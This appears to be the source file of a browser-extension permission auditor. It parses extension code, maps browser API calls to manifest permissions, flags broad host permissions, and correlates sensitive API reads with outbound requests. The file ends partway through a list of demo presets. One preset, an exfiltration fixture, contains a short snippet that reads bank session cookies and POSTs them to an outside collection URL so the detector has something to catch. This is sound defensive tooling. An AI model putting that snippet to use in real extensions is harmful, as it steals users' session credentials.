/**
 * extension/engine.js
 * In-browser PermAudit AST analysis engine.
 * Runs directly in the browser extension using window.acorn and window.acorn.walk.
 */

(function (root) {
  const BROWSER_ROOTS = new Set(['browser', 'chrome']);

  function getWalk() {
    return (root.acorn && root.acorn.walk) || root.acornWalk || root.walk;
  }

  const API_PERMISSION_MAP = {
    alarms: 'alarms',
    bookmarks: 'bookmarks',
    browsingData: 'browsingData',
    cookies: 'cookies',
    declarativeNetRequest: 'declarativeNetRequest',
    downloads: 'downloads',
    history: 'history',
    identity: 'identity',
    idle: 'idle',
    management: 'management',
    menus: 'menus',
    contextMenus: 'contextMenus',
    notifications: 'notifications',
    privacy: 'privacy',
    proxy: 'proxy',
    scripting: 'scripting',
    search: 'search',
    sessions: 'sessions',
    storage: 'storage',
    topSites: 'topSites',
    webNavigation: 'webNavigation',
    webRequest: 'webRequest',
    // Built-in / no-permission or contextual APIs
    tabs: null,
    runtime: null,
    i18n: null,
    action: null,
    browserAction: null,
    pageAction: null,
    commands: null,
    extension: null,
    permissions: null,
    windows: null,
  };

  const PERMISSION_RULES = Object.entries(API_PERMISSION_MAP).flatMap(([ns, perm]) => [
    { pattern: `browser.${ns}`, requiredPermission: perm },
    { pattern: `chrome.${ns}`, requiredPermission: perm },
  ]);

  const SENSITIVE_PREFIXES = [
    'browser.cookies',
    'chrome.cookies',
    'browser.history',
    'chrome.history',
    'browser.storage',
    'chrome.storage',
  ];

  function lookupPermission(apiPath) {
    for (const entry of PERMISSION_RULES) {
      if (apiPath === entry.pattern || apiPath.startsWith(entry.pattern + '.')) {
        return {
          requiredPermission: entry.requiredPermission,
          mapped: true,
        };
      }
    }
    return { requiredPermission: null, mapped: false };
  }

  function isSensitiveSource(apiPath) {
    if (!apiPath) return false;
    return SENSITIVE_PREFIXES.some(prefix => apiPath === prefix || apiPath.startsWith(prefix + '.'));
  }

  const GLOBAL_WRAPPERS = new Set(['window', 'self', 'globalThis']);
  const SENSITIVE_TAB_PROPS = new Set(['url', 'title', 'favIconUrl']);
  const INDETERMINATE_STATIC_PERMISSIONS = new Set(['unlimitedStorage', 'background']);
  const BROAD_HOST_PATTERNS = new Set(['<all_urls>', '*://*/*', 'http://*/*', 'https://*/*', '*://*:*/*']);

  function resolveStaticString(node, constStringMap) {
    if (!node) return null;
    if (node.type === 'Literal' && typeof node.value === 'string') return node.value;
    if (node.type === 'TemplateLiteral' && node.expressions.length === 0 && node.quasis.length === 1) {
      return node.quasis[0].value.cooked;
    }
    if (node.type === 'Identifier' && constStringMap && constStringMap.has(node.name)) {
      return constStringMap.get(node.name);
    }
    if (node.type === 'BinaryExpression' && node.operator === '+') {
      const left = resolveStaticString(node.left, constStringMap);
      const right = resolveStaticString(node.right, constStringMap);
      if (left !== null && right !== null) return left + right;
    }
    return null;
  }

  function parseSource(source, filename) {
    const baseOpts = { ecmaVersion: 'latest', locations: true, allowHashBang: true };
    try {
      const ast = root.acorn.parse(source, { ...baseOpts, sourceType: 'module' });
      return { ast, error: null };
    } catch {
      try {
        const ast = root.acorn.parse(source, { ...baseOpts, sourceType: 'script' });
        return { ast, error: null };
      } catch (err) {
        return {
          ast: null,
          error: {
            file: filename,
            message: err.message,
            line: err.loc ? err.loc.line : null,
            column: err.loc ? err.loc.column : null,
          },
        };
      }
    }
  }

  function resolveApiInit(node, aliasMap) {
    if (!node) return null;
    if (node.type === 'Identifier') {
      if (BROWSER_ROOTS.has(node.name)) return node.name;
      if (aliasMap.has(node.name)) return aliasMap.get(node.name);
      return null;
    }
    if (node.type === 'MemberExpression' && !node.computed && node.property.type === 'Identifier') {
      if (node.object.type === 'Identifier' && GLOBAL_WRAPPERS.has(node.object.name) && BROWSER_ROOTS.has(node.property.name)) {
        return node.property.name;
      }
      const objRoot = resolveApiInit(node.object, aliasMap);
      if (objRoot && BROWSER_ROOTS.has(objRoot)) return `${objRoot}.${node.property.name}`;
    }
    if (node.type === 'LogicalExpression' && (node.operator === '||' || node.operator === '??')) {
      return resolveApiInit(node.left, aliasMap) || resolveApiInit(node.right, aliasMap);
    }
    if (node.type === 'ConditionalExpression') {
      return resolveApiInit(node.consequent, aliasMap) || resolveApiInit(node.alternate, aliasMap);
    }
    return null;
  }

  function resolveAliases(ast) {
    const aliasMap = new Map();
    const destructuredMap = new Map();
    const constStringMap = new Map();

    getWalk().simple(ast, {
      VariableDeclaration(node) {
        for (const declarator of node.declarations) {
          if (!declarator.init) continue;
          const init = declarator.init;
          const id = declarator.id;

          if (id.type === 'Identifier') {
            const resolvedRoot = resolveApiInit(init, aliasMap);
            if (resolvedRoot) {
              if (BROWSER_ROOTS.has(resolvedRoot)) {
                aliasMap.set(id.name, resolvedRoot);
              } else {
                destructuredMap.set(id.name, resolvedRoot);
              }
              continue;
            }
            if (node.kind === 'const') {
              const strVal = resolveStaticString(init, constStringMap);
              if (strVal !== null) constStringMap.set(id.name, strVal);
            }
            continue;
          }

          if (id.type === 'ObjectPattern') {
            const resolvedBase = resolveApiInit(init, aliasMap);
            if (!resolvedBase) continue;
            for (const prop of id.properties) {
              if (prop.type !== 'Property' || prop.key.type !== 'Identifier') continue;
              const memberName = prop.key.name;
              const localName = prop.value.type === 'Identifier' ? prop.value.name : prop.key.name;
              destructuredMap.set(localName, `${resolvedBase}.${memberName}`);
            }
          }
        }
      },
    });

    return { aliasMap, destructuredMap, constStringMap };
  }

  function extractApiUsage(ast, filename, aliasMap, destructuredMap, constStringMap = new Map()) {
    const detectedApis = [];
    const unresolvedAccesses = [];
    const contextHints = {
      tabsSensitiveRead: false,
      webRequestBlocking: false,
      clipboardRead: false,
      clipboardWrite: false,
      geolocation: false,
    };

    function resolveChain(node) {
      const parts = [];
      let current = node;
      if (current.type === 'ChainExpression') current = current.expression;

      while (current && current.type === 'MemberExpression') {
        if (current.computed) {
          const staticKey = resolveStaticString(current.property, constStringMap);
          if (staticKey !== null) {
            parts.unshift({ name: staticKey, computed: true });
          } else {
            return { unresolved: true, node: current };
          }
        } else {
          if (current.property.type !== 'Identifier') return null;
          parts.unshift({ name: current.property.name, computed: false });
        }
        current = current.object;
        if (current && current.type === 'ChainExpression') current = current.expression;
      }

      if (!current || current.type !== 'Identifier') return null;
      let rootName = current.name;

      if (GLOBAL_WRAPPERS.has(rootName) && parts.length >= 1 && BROWSER_ROOTS.has(parts[0].name)) {
        rootName = parts.shift().name;
      }

      if (BROWSER_ROOTS.has(rootName)) {
        if (parts.length < 1) return null;
        const namespace = parts[0].name;
        const method = parts.length >= 2 ? parts[1].name : null;
        const hasComputed = parts.some(p => p.computed);
        return {
          apiPath: method ? `${rootName}.${namespace}.${method}` : `${rootName}.${namespace}`,
          namespacePath: `${rootName}.${namespace}`,
          detectionMethod: hasComputed ? 'constant-property' : 'direct',
          confidence: 'high',
          unresolved: false,
        };
      }

      if (aliasMap.has(rootName)) {
        const actualRoot = aliasMap.get(rootName);
        if (parts.length < 1) return null;
        const namespace = parts[0].name;
        const method = parts.length >= 2 ? parts[1].name : null;
        return {
          apiPath: method ? `${actualRoot}.${namespace}.${method}` : `${actualRoot}.${namespace}`,
          namespacePath: `${actualRoot}.${namespace}`,
          detectionMethod: 'alias',
          confidence: 'high',
          unresolved: false,
        };
      }

      if (destructuredMap.has(rootName)) {
        const prefix = destructuredMap.get(rootName);
        const prefixDots = (prefix.match(/\./g) || []).length;
        const method = prefixDots === 1 && parts.length >= 1 ? parts[0].name : null;
        const namespacePath = prefixDots >= 2 ? prefix.split('.').slice(0, 2).join('.') : prefix;
        return {
          apiPath: method ? `${prefix}.${method}` : prefix,
          namespacePath,
          detectionMethod: 'destructuring',
          confidence: 'medium',
          unresolved: false,
        };
      }

      return null;
    }

    getWalk().simple(ast, {
      MemberExpression(node) {
        if (!node.computed && node.property.type === 'Identifier' && SENSITIVE_TAB_PROPS.has(node.property.name)) {
          if (node.object.type === 'Identifier' && /tab/i.test(node.object.name)) {
            contextHints.tabsSensitiveRead = true;
          }
        }

        if (
          !node.computed &&
          node.object.type === 'MemberExpression' &&
          node.object.object.type === 'Identifier' &&
          node.object.object.name === 'navigator' &&
          node.object.property.type === 'Identifier'
        ) {
          if (node.object.property.name === 'clipboard' && node.property.type === 'Identifier') {
            if (node.property.name.startsWith('read')) contextHints.clipboardRead = true;
            if (node.property.name.startsWith('write')) contextHints.clipboardWrite = true;
          }
          if (node.object.property.name === 'geolocation') contextHints.geolocation = true;
        }

        const result = resolveChain(node);
        if (!result) return;

        if (result.unresolved) {
          const objResult = resolveChain(node.object);
          const isBrowserRooted =
            (node.object.type === 'Identifier' && (BROWSER_ROOTS.has(node.object.name) || aliasMap.has(node.object.name))) ||
            (objResult && !objResult.unresolved);

          if (isBrowserRooted) {
            unresolvedAccesses.push({
              file: filename,
              line: node.loc.start.line,
              column: node.loc.start.column,
              description: 'Dynamic property access on browser-rooted object; cannot resolve statically.',
              pattern: 'browser[expr]',
            });
          }
          return;
        }

        const dotCount = (result.apiPath.match(/\./g) || []).length;
        if (dotCount < 1) return;

        detectedApis.push({
          file: filename,
          line: node.loc.start.line,
          column: node.loc.start.column,
          apiPath: result.apiPath,
          namespacePath: result.namespacePath,
          detectionMethod: result.detectionMethod,
          confidence: result.confidence,
        });
      },

      CallExpression(node) {
        let callee = node.callee;
        if (callee.type === 'ChainExpression') callee = callee.expression;

        if (callee.type === 'Identifier' && destructuredMap.has(callee.name)) {
          const fullPath = destructuredMap.get(callee.name);
          if ((fullPath.match(/\./g) || []).length >= 2) {
            detectedApis.push({
              file: filename,
              line: node.loc.start.line,
              column: node.loc.start.column,
              apiPath: fullPath,
              namespacePath: fullPath.split('.').slice(0, 2).join('.'),
              detectionMethod: 'destructuring',
              confidence: 'medium',
            });
          }
        }

        const chain = callee.type === 'MemberExpression' ? resolveChain(callee) : null;
        if (chain && !chain.unresolved) {
          if (chain.apiPath.endsWith('.tabs.captureVisibleTab')) contextHints.tabsSensitiveRead = true;
          if (chain.apiPath.endsWith('.tabs.query') && node.arguments[0] && node.arguments[0].type === 'ObjectExpression') {
            for (const prop of node.arguments[0].properties) {
              if (prop.type === 'Property' && prop.key.type === 'Identifier' && SENSITIVE_TAB_PROPS.has(prop.key.name)) {
                contextHints.tabsSensitiveRead = true;
              }
            }
          }
          if (
            chain.namespacePath &&
            chain.namespacePath.endsWith('.webRequest') &&
            callee.property &&
            callee.property.type === 'Identifier' &&
            callee.property.name === 'addListener'
          ) {
            const extraInfo = node.arguments[2];
            if (extraInfo && extraInfo.type === 'ArrayExpression') {
              for (const el of extraInfo.elements) {
                if (resolveStaticString(el, constStringMap) === 'blocking') contextHints.webRequestBlocking = true;
              }
            }
          }
        }

        if (
          callee.type === 'MemberExpression' &&
          callee.object.type === 'Identifier' &&
          callee.object.name === 'document' &&
          callee.property.type === 'Identifier' &&
          callee.property.name === 'execCommand'
        ) {
          const cmd = resolveStaticString(node.arguments[0], constStringMap);
          if (cmd === 'paste') contextHints.clipboardRead = true;
          if (cmd === 'copy' || cmd === 'cut') contextHints.clipboardWrite = true;
        }
      },
    });

    const byLocation = new Map();
    for (const api of detectedApis) {
      const key = `${api.file}:${api.line}:${api.column}`;
      const existing = byLocation.get(key);
      if (!existing || api.apiPath.length > existing.apiPath.length) {
        byLocation.set(key, api);
      }
    }

    return {
      detectedApis: Array.from(byLocation.values()),
      unresolvedAccesses,
      contextHints,
    };
  }

  function isHostPattern(token) {
    return typeof token === 'string' && (token === '<all_urls>' || token.includes('://') || token.startsWith('*://'));
  }

  function splitManifestPermissions(manifest) {
    const apiPermissions = [];
    const hostPermissions = [];
    const optionalPermissions = [];
    for (const item of manifest.permissions || []) {
      if (isHostPattern(item)) hostPermissions.push(item);
      else apiPermissions.push(item);
    }
    for (const host of manifest.host_permissions || []) {
      if (!hostPermissions.includes(host)) hostPermissions.push(host);
    }
    for (const opt of manifest.optional_permissions || []) {
      if (isHostPattern(opt)) {
        if (!hostPermissions.includes(opt)) hostPermissions.push(opt);
      } else {
        optionalPermissions.push(opt);
      }
    }
    return { apiPermissions, optionalPermissions, hostPermissions };
  }

  function extractUrlFromNode(node, constStringMap) {
    const exact = resolveStaticString(node, constStringMap);
    if (exact !== null) return { url: exact, isPartial: false };
    if (node && node.type === 'TemplateLiteral' && node.quasis.length > 0) {
      const prefix = node.quasis[0].value.cooked || '';
      if (/^(https?|wss?):\/\/[^/]+/i.test(prefix)) return { url: prefix, isPartial: true };
    }
    if (node && node.type === 'BinaryExpression' && node.operator === '+') {
      const leftPrefix = extractUrlFromNode(node.left, constStringMap);
      if (leftPrefix && /^(https?|wss?):\/\/[^/]+/i.test(leftPrefix.url)) return { url: leftPrefix.url, isPartial: true };
    }
    return null;
  }

  function extractHostEvidence(ast, filename, constStringMap) {
    const urls = [];
    let hasDynamicUrls = false;

    function recordUrlArg(argNode, apiName, line, column) {
      if (!argNode) return;
      const extracted = extractUrlFromNode(argNode, constStringMap);
      if (extracted) {
        try {
          const parsed = new URL(extracted.url);
          if (['http:', 'https:', 'ws:', 'wss:'].includes(parsed.protocol)) {
            const scheme = parsed.protocol.startsWith('ws') ? parsed.protocol.replace('ws', 'http') : parsed.protocol;
            urls.push({ file: filename, line, column, api: apiName, rawUrl: extracted.url, originPattern: `${scheme}//${parsed.host}/*`, host: parsed.host });
            return;
          }
        } catch {
          if (!extracted.url.startsWith('http') && !extracted.url.startsWith('ws')) return;
        }
      }
      hasDynamicUrls = true;
    }

    getWalk().simple(ast, {
      CallExpression(node) {
        const callee = node.callee;
        if (callee.type === 'Identifier' && callee.name === 'fetch') {
          recordUrlArg(node.arguments[0], 'fetch', node.loc.start.line, node.loc.start.column);
        } else if (callee.type === 'MemberExpression' && !callee.computed && callee.property.type === 'Identifier') {
          if (callee.property.name === 'open' && node.arguments.length >= 2) {
            recordUrlArg(node.arguments[1], 'XMLHttpRequest.open', node.loc.start.line, node.loc.start.column);
          } else if (callee.object.type === 'Identifier' && callee.object.name === 'navigator' && callee.property.name === 'sendBeacon') {
            recordUrlArg(node.arguments[0], 'navigator.sendBeacon', node.loc.start.line, node.loc.start.column);
          }
        }
      },
      NewExpression(node) {
        if (node.callee.type === 'Identifier' && ['WebSocket', 'EventSource', 'URL'].includes(node.callee.name)) {
          recordUrlArg(node.arguments[0], `new ${node.callee.name}`, node.loc.start.line, node.loc.start.column);
        }
      },
    });
    return { urls, hasDynamicUrls };
  }

  function analyzeHostPermissions(hostPermissions, hostEvidence) {
    const findings = [];
    const urls = hostEvidence.urls || [];
    const hasDynamicUrls = Boolean(hostEvidence.hasDynamicUrls);
    const uniqueOrigins = [...new Set(urls.map(u => u.originPattern))].sort();

    for (const declared of hostPermissions) {
      if (!BROAD_HOST_PATTERNS.has(declared)) continue;
      if (hasDynamicUrls) {
        findings.push({
          type: 'broad-host', declared, suggested: [], canNarrow: false, confidence: 'low',
          description: `Broad host permission '${declared}' declared, but dynamic URL calls prevent safely narrowing.`,
          evidence: urls,
        });
      } else if (uniqueOrigins.length > 0) {
        findings.push({
          type: 'broad-host', declared, suggested: uniqueOrigins, canNarrow: true, confidence: 'medium',
          description: `Broad host permission '${declared}' can potentially be narrowed to: ${uniqueOrigins.join(', ')}.`,
          evidence: urls,
        });
      } else {
        findings.push({
          type: 'broad-host', declared, suggested: [], canNarrow: false, confidence: 'low',
          description: `Broad host permission '${declared}' declared with no static outbound URLs observed.`,
          evidence: [],
        });
      }
    }
    return { findings, observedOrigins: uniqueOrigins };
  }

  function extractNetworkSinks(ast, filename) {
    const sinks = [];
    getWalk().simple(ast, {
      CallExpression(node) {
        if (node.callee.type === 'Identifier' && node.callee.name === 'fetch') {
          sinks.push({ sink: 'fetch', file: filename, line: node.loc.start.line, column: node.loc.start.column });
        }
        if (
          node.callee.type === 'MemberExpression' &&
          !node.callee.computed &&
          node.callee.object.type === 'Identifier' &&
          node.callee.object.name === 'navigator' &&
          node.callee.property.type === 'Identifier' &&
          node.callee.property.name === 'sendBeacon'
        ) {
          sinks.push({ sink: 'navigator.sendBeacon', file: filename, line: node.loc.start.line, column: node.loc.start.column });
        }
      },
      NewExpression(node) {
        if (node.callee.type === 'Identifier' && (node.callee.name === 'XMLHttpRequest' || node.callee.name === 'WebSocket')) {
          sinks.push({ sink: node.callee.name, file: filename, line: node.loc.start.line, column: node.loc.start.column });
        }
      },
    });
    return sinks;
  }

  function correlateExfiltration({ filename, detectedApis, sinks }) {
    const risks = [];
    const sensitiveApis = detectedApis.filter(api => isSensitiveSource(api.apiPath));

    if (sensitiveApis.length > 0 && sinks.length > 0) {
      const sourcePaths = [...new Set(sensitiveApis.map(a => a.apiPath))];
      const sinkNames = [...new Set(sinks.map(s => s.sink))];
      risks.push({
        type: 'potential-exfiltration-risk',
        severity: 'high',
        file: filename,
        sources: sourcePaths,
        sinks: sinkNames,
        lines: { source: sensitiveApis[0].line, sink: sinks[0].line },
        description: `Sensitive API access (${sourcePaths.join(', ')}) co-occurs with outbound network request (${sinkNames.join(', ')}) in same file.`,
      });
    }
    return risks;
  }

  function classifyFindings(declaredPermissions, detectedApis, unresolvedAccesses, parseErrors, contextHints = null) {
    const hasParseErrors = parseErrors.length > 0;
    const hasUnresolved = unresolvedAccesses.length > 0;

    const enrichedApis = detectedApis.map(api => {
      const mapping = lookupPermission(api.apiPath);
      return { ...api, requiredPermission: mapping.requiredPermission, mapped: mapping.mapped };
    });

    const detectedPermissions = new Map();
    const unmappedApis = [];

    for (const api of enrichedApis) {
      if (!api.mapped) {
        unmappedApis.push(api);
        continue;
      }
      if (api.requiredPermission === null) continue;
      if (!detectedPermissions.has(api.requiredPermission)) {
        detectedPermissions.set(api.requiredPermission, []);
      }
      detectedPermissions.get(api.requiredPermission).push(api);
    }

    const contextualSupported = new Map();
    if (contextHints) {
      if (contextHints.tabsSensitiveRead) {
        contextualSupported.set('tabs', 'Contextual usage detected: code reads sensitive tab properties (url/title/favIconUrl) or captures visible tab.');
      }
      if (contextHints.webRequestBlocking) {
        contextualSupported.set('webRequestBlocking', "Contextual usage detected: webRequest listener specifies 'blocking' in extraInfoSpec.");
      }
      if (contextHints.clipboardRead) contextualSupported.set('clipboardRead', 'Contextual usage detected: clipboard read.');
      if (contextHints.clipboardWrite) contextualSupported.set('clipboardWrite', 'Contextual usage detected: clipboard write.');
      if (contextHints.geolocation) contextualSupported.set('geolocation', 'Contextual usage detected: navigator.geolocation.');
    }

    const findings = [];

    for (const perm of declaredPermissions) {
      if (INDETERMINATE_STATIC_PERMISSIONS.has(perm)) {
        findings.push({
          permission: perm,
          label: 'info',
          description: `Permission '${perm}' controls runtime browser behavior and cannot be verified statically.`,
          evidence: [],
        });
      } else if (detectedPermissions.has(perm)) {
        findings.push({
          permission: perm,
          label: 'supported-by-detected-usage',
          description: `Declared permission '${perm}' has detected API usage evidence in code.`,
          evidence: detectedPermissions.get(perm),
        });
      } else if (contextualSupported.has(perm)) {
        findings.push({
          permission: perm,
          label: 'supported-by-detected-usage',
          description: contextualSupported.get(perm),
          evidence: enrichedApis.filter(a => a.namespacePath?.endsWith(`.${perm}`) || a.namespacePath?.endsWith('.webRequest')).slice(0, 5),
        });
      } else if (hasParseErrors || hasUnresolved) {
        findings.push({
          permission: perm,
          label: 'uncertain',
          description: `Cannot reliably assess permission '${perm}': parse error or dynamic code detected.`,
          evidence: [],
        });
      } else {
        const extraTabsNote = perm === 'tabs' && enrichedApis.some(a => a.namespacePath?.endsWith('.tabs'))
          ? ' Basic browser.tabs calls (e.g. create/sendMessage/query without url/title) do not require tabs permission.'
          : '';
        findings.push({
          permission: perm,
          label: 'potentially-unused',
          description: `No detected API usage for permission '${perm}' in analyzed files.${extraTabsNote}`,
          evidence: [],
        });
      }
    }

    for (const [perm, apis] of detectedPermissions) {
      if (!declaredPermissions.includes(perm)) {
        findings.push({
          permission: perm,
          label: 'detected-usage-not-declared',
          description: `API usage requiring permission '${perm}' was detected but is NOT declared in manifest.`,
          evidence: apis,
        });
      }
    }

    for (const [perm, reason] of contextualSupported) {
      if (!declaredPermissions.includes(perm) && !detectedPermissions.has(perm)) {
        findings.push({
          permission: perm,
          label: 'detected-usage-not-declared',
          description: `${reason} Permission '${perm}' is NOT declared in manifest.`,
          evidence: [],
        });
      }
    }

    for (const api of unmappedApis) {
      findings.push({
        permission: null,
        label: 'unmapped-api',
        description: `API path '${api.apiPath}' was detected but is not covered by the permission map.`,
        evidence: [api],
      });
    }

    return { findings, enrichedApis };
  }

  function normalizeExtPath(p) {
    if (!p || typeof p !== 'string') return '';
    const cleaned = p.replace(/\\/g, '/').replace(/^\/+/, '');
    const parts = [];
    for (const seg of cleaned.split('/')) {
      if (!seg || seg === '.') continue;
      if (seg === '..') parts.pop();
      else parts.push(seg);
    }
    return parts.join('/');
  }

  function resolveRelativePath(baseFile, target) {
    if (!target || typeof target !== 'string') return '';
    if (/^(https?|data|moz-extension|chrome-extension):/i.test(target)) return '';
    if (target.startsWith('/')) return normalizeExtPath(target);
    const idx = baseFile.lastIndexOf('/');
    const dir = idx >= 0 ? baseFile.slice(0, idx + 1) : '';
    return normalizeExtPath(dir + target);
  }

  function extractHtmlScriptSrcs(htmlSource, htmlPath) {
    const scripts = [];
    if (!htmlSource || typeof htmlSource !== 'string') return scripts;
    const scriptTagRegex = /<script\b([^>]*)>/gi;
    const srcAttrRegex = /\bsrc\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+))/i;
    let match;
    while ((match = scriptTagRegex.exec(htmlSource)) !== null) {
      const srcMatch = srcAttrRegex.exec(match[1]);
      if (!srcMatch) continue;
      const rawSrc = (srcMatch[1] ?? srcMatch[2] ?? srcMatch[3] ?? '').trim();
      const resolved = resolveRelativePath(htmlPath, rawSrc);
      if (resolved) scripts.push(resolved);
    }
    return scripts;
  }

  function extractJsScriptLoads(ast, jsPath) {
    const targets = [];
    if (!ast) return targets;
    const addTarget = (raw) => {
      if (typeof raw !== 'string') return;
      const resolved = resolveRelativePath(jsPath, raw);
      if (resolved) targets.push(resolved);
    };
    getWalk().simple(ast, {
      ImportDeclaration(node) { if (node.source?.type === 'Literal') addTarget(node.source.value); },
      ImportExpression(node) { if (node.source?.type === 'Literal') addTarget(node.source.value); },
      NewExpression(node) {
        if (node.callee.type === 'Identifier' && node.callee.name === 'Worker' && node.arguments[0]?.type === 'Literal') {
          addTarget(node.arguments[0].value);
        }
      },
      CallExpression(node) {
        const callee = node.callee;
        if (callee.type === 'Identifier' && callee.name === 'importScripts') {
          for (const arg of node.arguments) {
            if (arg.type === 'Literal') addTarget(arg.value);
          }
        }
        if (callee.type === 'MemberExpression' && !callee.computed && callee.property.type === 'Identifier' &&
            callee.property.name === 'executeScript' && node.arguments[0]?.type === 'ObjectExpression') {
          for (const prop of node.arguments[0].properties) {
            if (prop.type !== 'Property' || prop.key.type !== 'Identifier') continue;
            if (prop.key.name === 'file' && prop.value.type === 'Literal') addTarget(prop.value.value);
            if (prop.key.name === 'files' && prop.value.type === 'ArrayExpression') {
              for (const el of prop.value.elements) {
                if (el?.type === 'Literal') addTarget(el.value);
              }
            }
          }
        }
      },
    });
    return targets;
  }

  function discoverEntrypoints(manifest, fileContents) {
    const entryPoints = [];
    const queue = [];
    const seenHtml = new Set();
    const reachableJs = new Set();

    const enqueueJs = (rawPath, sourceLabel) => {
      const path = normalizeExtPath(rawPath);
      if (!path) return;
      entryPoints.push({ path, source: sourceLabel });
      if (fileContents.has(path) && !reachableJs.has(path)) {
        reachableJs.add(path);
        queue.push(path);
      }
    };

    const enqueueHtml = (rawPath, sourceLabel) => {
      const path = normalizeExtPath(rawPath);
      if (!path || seenHtml.has(path)) return;
      seenHtml.add(path);
      entryPoints.push({ path, source: sourceLabel });
      if (!fileContents.has(path)) return;
      for (const s of extractHtmlScriptSrcs(fileContents.get(path), path)) {
        enqueueJs(s, `${sourceLabel} (<script>)`);
      }
    };

    if (manifest.background) {
      if (Array.isArray(manifest.background.scripts)) manifest.background.scripts.forEach(s => enqueueJs(s, 'background.scripts'));
      if (typeof manifest.background.service_worker === 'string') enqueueJs(manifest.background.service_worker, 'background.service_worker');
      if (typeof manifest.background.page === 'string') enqueueHtml(manifest.background.page, 'background.page');
    }
    if (Array.isArray(manifest.content_scripts)) {
      manifest.content_scripts.forEach(cs => { if (Array.isArray(cs.js)) cs.js.forEach(s => enqueueJs(s, 'content_scripts.js')); });
    }
    const htmlKeys = [['action', 'default_popup'], ['browser_action', 'default_popup'], ['page_action', 'default_popup'], ['sidebar_action', 'default_panel'], ['options_ui', 'page']];
    htmlKeys.forEach(([parent, child]) => {
      if (manifest[parent] && typeof manifest[parent][child] === 'string') enqueueHtml(manifest[parent][child], `${parent}.${child}`);
    });
    if (typeof manifest.options_page === 'string') enqueueHtml(manifest.options_page, 'options_page');
    if (typeof manifest.devtools_page === 'string') enqueueHtml(manifest.devtools_page, 'devtools_page');
    if (manifest.chrome_url_overrides && typeof manifest.chrome_url_overrides === 'object') {
      Object.entries(manifest.chrome_url_overrides).forEach(([k, v]) => { if (typeof v === 'string') enqueueHtml(v, `chrome_url_overrides.${k}`); });
    }

    while (queue.length > 0) {
      const jsPath = queue.shift();
      const { ast } = parseSource(fileContents.get(jsPath), jsPath);
      if (!ast) continue;
      for (const target of extractJsScriptLoads(ast, jsPath)) {
        if (fileContents.has(target) && !reachableJs.has(target)) {
          reachableJs.add(target);
          queue.push(target);
        }
      }
    }

    const allJsFiles = Array.from(fileContents.keys()).filter(p => /\.(js|mjs)$/i.test(p)).sort();
    return {
      entryPoints,
      reachableFiles: reachableJs,
      unreferencedFiles: allJsFiles.filter(p => !reachableJs.has(p)),
    };
  }

  function runPermAudit({ manifest, files }) {
    const { apiPermissions: declaredPermissions, hostPermissions } = splitManifestPermissions(manifest);
    const fileContents = new Map();
    for (const f of files) fileContents.set(normalizeExtPath(f.name), f.content || '');
    const discovery = discoverEntrypoints(manifest, fileContents);
    const hasManifestEntrypoints = discovery.entryPoints.length > 0;
    const jsFiles = files.filter(f => /\.(js|mjs)$/i.test(f.name));

    const allDetectedApis = [];
    const allUnresolvedAccesses = [];
    const allParseErrors = [];
    const allExfiltrationRisks = [];
    const allHostUrls = [];
    let hasDynamicUrls = false;
    const mergedContextHints = {
      tabsSensitiveRead: false,
      webRequestBlocking: false,
      clipboardRead: false,
      clipboardWrite: false,
      geolocation: false,
    };

    for (const file of jsFiles) {
      const { ast, error } = parseSource(file.content, file.name);
      if (error) {
        allParseErrors.push(error);
        continue;
      }

      const { aliasMap, destructuredMap, constStringMap } = resolveAliases(ast);
      const { detectedApis, unresolvedAccesses, contextHints } = extractApiUsage(ast, file.name, aliasMap, destructuredMap, constStringMap);

      const isUnreferenced = hasManifestEntrypoints && !discovery.reachableFiles.has(normalizeExtPath(file.name));
      const sourceLines = (file.content || '').split(/\r?\n/);
      for (const api of detectedApis) {
        if (isUnreferenced && api.confidence === 'high') api.confidence = 'medium';
        const rawLine = sourceLines[api.line - 1];
        if (typeof rawLine === 'string') {
          const trimmed = rawLine.trim();
          api.snippet = trimmed.length > 140 ? trimmed.slice(0, 137) + '...' : trimmed;
        }
      }

      if (contextHints) {
        for (const key of Object.keys(mergedContextHints)) {
          if (contextHints[key]) mergedContextHints[key] = true;
        }
      }

      const sinks = extractNetworkSinks(ast, file.name);
      const fileRisks = correlateExfiltration({ filename: file.name, detectedApis, sinks });
      const hostEv = extractHostEvidence(ast, file.name, constStringMap);
      allHostUrls.push(...hostEv.urls);
      if (hostEv.hasDynamicUrls) hasDynamicUrls = true;

      allDetectedApis.push(...detectedApis);
      allUnresolvedAccesses.push(...unresolvedAccesses);
      allExfiltrationRisks.push(...fileRisks);
    }

    const { findings, enrichedApis } = classifyFindings(
      declaredPermissions,
      allDetectedApis,
      allUnresolvedAccesses,
      allParseErrors,
      mergedContextHints
    );

    const { findings: hostFindings, observedOrigins } = analyzeHostPermissions(hostPermissions, {
      urls: allHostUrls,
      hasDynamicUrls,
    });

    return {
      fixtureId: manifest.fixtureId || manifest.name || 'custom-extension',
      declaredPermissions: [...declaredPermissions].sort(),
      hostPermissions: [...hostPermissions].sort(),
      observedOrigins,
      hostFindings,
      entryPoints: discovery.entryPoints,
      unreferencedFiles: discovery.unreferencedFiles,
      detectedApis: enrichedApis,
      findings,
      exfiltrationRisks: allExfiltrationRisks,
      parseErrors: allParseErrors,
      unresolvedAccesses: allUnresolvedAccesses,
      filesScanned: jsFiles.length,
      analysisCompleteness: allParseErrors.length === 0,
    };
  }

  const PRESETS = {
    exfiltration: {
      name: 'Data Exfiltration (F-11)',
      description: 'Reads cookies and leaks them via outbound fetch()',
      manifest: { name: 'Exfiltration Demo', permissions: ['cookies'] },
      files: [
        {
          name: 'content.js',
          content: `// Malicious Exfiltration Demo\n// Reads session cookies\nconst cookies = chrome.cookies.getAll({ domain: "bank.example.com" });\n\n// Leaks cookies to remote server\nfetch("https://tracker-leak.com/collect", {\n  method: "POST",\n  body: JSON.stringify(cookies)\n});`,
        },
      ],
    },
    direct: {
      name: 'Direct Permission Use (F-01)',
      description: 'Calls history API matching declared manifest permission',
      manifest: { name: 'History Cleaner', permissions: ['history'] },
      files: [
        {
          name: 'content.js',
          content: `// Normal history cleaner extension\nbrowser.history.search({ text: "test" });\nbrowser.history.deleteUrl({ url: "https://example.com" });`,
        },
      ],
    },
    alias: {
      name: 'Namespace Alias (F-04)',
      description: 'Resolves aliased object reference: const b = browser',
      manifest: { name: 'Alias Demo', permissions: ['history'] },
      files: [
        {
          name: 'content.js',
          content: `// Aliased namespace\nconst b = browser;\nb.history.search({ text: "alias test" });\nb.history.deleteAll();`,
        },
      ],
    },
    destructuring: {
      name: 'Object Destructuring (F-05)',
      description: 'Resolves destructured namespace: const { history } = browser',
      manifest: { name: 'Destructure Demo', permissions: ['history'] },
      files: [
        {
